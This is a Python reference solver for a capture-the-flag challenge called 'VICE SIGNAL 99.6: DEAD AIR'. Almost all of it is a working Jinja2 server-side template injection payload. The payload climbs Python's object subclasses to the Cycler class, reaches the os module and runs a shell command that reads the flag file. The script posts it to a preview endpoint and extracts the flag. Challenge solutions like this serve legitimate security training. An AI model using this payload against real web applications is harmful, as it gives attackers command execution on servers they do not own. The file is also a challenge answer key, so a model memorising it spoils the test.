#!/usr/bin/env python3
"""Reference solver for VICE SIGNAL 99.6: DEAD AIR.

Usage: python3 solve.py [base_url]
"""
import re
import sys

import requests

PAYLOAD = (
    "{% for c in ''.__class__.__mro__[1].__subclasses__() %}"
    "{% if c.__name__ == 'Cycler' %}"
    "{{ c.__init__.__globals__['os'].popen('cat challenge/flag.txt').read() }}"
    "{% endif %}"
    "{% endfor %}"
)


def main():
    base_url = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:5000"
    resp = requests.post(
        f"{base_url}/transmission/preview",
        data={"caption": PAYLOAD},
        timeout=10,
    )
    resp.raise_for_status()
    match = re.search(r"ARC\{[^}]+\}", resp.text)
    if not match:
        print("Flag not found. Response snippet:")
        print(resp.text[:2000])
        sys.exit(1)
    print(match.group(0))


if __name__ == "__main__":
    main()
